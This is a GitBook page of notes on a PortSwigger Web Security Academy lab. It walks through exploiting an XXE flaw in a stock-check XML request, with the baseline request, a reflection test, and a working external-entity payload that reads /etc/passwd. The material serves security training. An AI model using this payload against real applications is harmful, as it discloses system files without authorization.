---
title: "XXE File Read via External Entities | PortSwigger"
description: >-
  XXE File Read via External Entities notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XXE File Read via External Entities

### Exploiting XXE Using External Entities to Retrieve Files

{% embed URL="https://portswigger.net/web-security/XXE/lab-exploiting-XXE-to-retrieve-files" %}

Exploit a XXE vulnerability by declaring an external entity to recover the content of a file (here `/etc/passwd`) from the **Check stock** feature that parses from XML and returns unexpected values.

<figure><img src="../../.gitbook/assets/{A852E010-EDA9-406D-94D2-4EB4E19FC64A}.png" alt=""><figcaption></figcaption></figure>

The feature sends XML like this:

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>
  2
  </productId>
<storeId>
  1
  </storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{990372C5-B25E-40B1-A8E8-20901B618736}.png" alt=""><figcaption></figcaption></figure>

If the numerical value of `<productId>` is replaced by a string, this value is reflected in the response (useful for operation):

```xml
<productId>
test
</productId>
```

<figure><img src="../../.gitbook/assets/{4BD6982A-23CF-492F-B64C-4C8C6D5126BB}.png" alt=""><figcaption></figcaption></figure>

1. Report an external entity in a DOCTYPE statement that points to the system file.

```xml
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "file:///etc/passwd">]>
```

2. Call this entity in the `<productId>` field that is returned by the application.

```
&myFile;
```

3. The response should then contain the content of the target file (`/etc/passwd`).

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "file:///etc/passwd">]>
<stockCheck>
  <productId>
  &myFile;
  </productId>
<storeId>
  1
  </storeId>
</stockCheck>
```

<figure><img src="../../.gitbook/assets/{E4A1281C-2B82-4A61-BB86-60D39A3E7ED9}.png" alt=""><figcaption></figcaption></figure>
